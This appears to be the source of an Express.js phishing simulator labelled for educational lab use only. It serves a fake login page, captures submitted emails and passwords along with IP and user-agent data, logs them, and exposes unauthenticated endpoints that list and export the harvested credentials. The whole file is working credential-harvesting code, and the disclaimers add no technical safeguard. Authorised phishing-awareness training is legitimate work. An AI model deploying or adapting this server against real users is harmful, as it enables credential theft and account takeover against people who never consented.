/**
 * ============================================================
 *  PhishGuard-EDU — Educational Phishing Simulation Server
 *  FOR ACADEMIC / LAB USE ONLY — NOT FOR MALICIOUS PURPOSES
 * ============================================================
 */

const express = require('express');
const path = require('path');
const fs = require('fs');

const app = express();
const PORT = 3000;

// In-memory storage for captured credentials (educational demo)
let capturedData = [];
let campaignStats = {
  totalVisits: 0,
  totalSubmissions: 0,
  startTime: new Date().toISOString(),
  uniqueIPs: new Set()
};

app.use(express.json());
app.use(express.urlencoded({ extended: true }));
app.use(express.static(path.join(__dirname, 'public')));

// ─── Phishing Page Routes ────────────────────────────────────

// Serve the phishing login page
app.get('/', (req, res) => {
  campaignStats.totalVisits++;
  campaignStats.uniqueIPs.add(req.ip);
  res.sendFile(path.join(__dirname, 'public', 'phish.html'));
});

// Capture submitted credentials
app.post('/login', (req, res) => {
  const entry = {
    id: capturedData.length + 1,
    timestamp: new Date().toISOString(),
    email: req.body.email || 'N/A',
    password: req.body.password || 'N/A',
    ip: req.ip,
    userAgent: req.headers['user-agent'] || 'Unknown',
    referer: req.headers['referer'] || 'Direct'
  };

  capturedData.push(entry);
  campaignStats.totalSubmissions++;

  console.log(`\n[+] Credential captured from ${req.ip}`);
  console.log(`    Email: ${entry.email}`);
  console.log(`    Time:  ${entry.timestamp}\n`);

  // Redirect to a "session expired" or real page after capture
  res.redirect('/redirect.html');
});

// ─── Admin Dashboard Routes ──────────────────────────────────

// Serve admin dashboard
app.get('/admin', (req, res) => {
  res.sendFile(path.join(__dirname, 'public', 'admin.html'));
});

// API: Get all captured data
app.get('/api/captures', (req, res) => {
  res.json({
    success: true,
    data: capturedData,
    stats: {
      totalVisits: campaignStats.totalVisits,
      totalSubmissions: campaignStats.totalSubmissions,
      uniqueVisitors: campaignStats.uniqueIPs.size,
      conversionRate: campaignStats.totalVisits > 0
        ? ((campaignStats.totalSubmissions / campaignStats.totalVisits) * 100).toFixed(1)
        : '0.0',
      uptime: campaignStats.startTime
    }
  });
});

// API: Clear all captured data
app.post('/api/clear', (req, res) => {
  capturedData = [];
  campaignStats = {
    totalVisits: 0,
    totalSubmissions: 0,
    startTime: new Date().toISOString(),
    uniqueIPs: new Set()
  };
  res.json({ success: true, message: 'All data cleared' });
});

// API: Export data as JSON
app.get('/api/export', (req, res) => {
  res.setHeader('Content-Disposition', 'attachment; filename=phishguard-captures.json');
  res.json(capturedData);
});

// ─── Start Server ────────────────────────────────────────────

app.listen(PORT, () => {
  console.log(`
╔═══════════════════════════════════════════════════════════╗
║           PhishGuard-EDU — Phishing Simulator             ║
║       ⚠️  FOR EDUCATIONAL / LAB USE ONLY  ⚠️              ║
╠═══════════════════════════════════════════════════════════╣
║                                                           ║
║  🎣 Phishing Page:    http://localhost:${PORT}              ║
║  📊 Admin Dashboard:  http://localhost:${PORT}/admin        ║
║                                                           ║
║  WARNING: Unauthorized use of this tool against real       ║
║  targets is ILLEGAL. Use only in controlled lab settings.  ║
║                                                           ║
╚═══════════════════════════════════════════════════════════╝
  `);
});
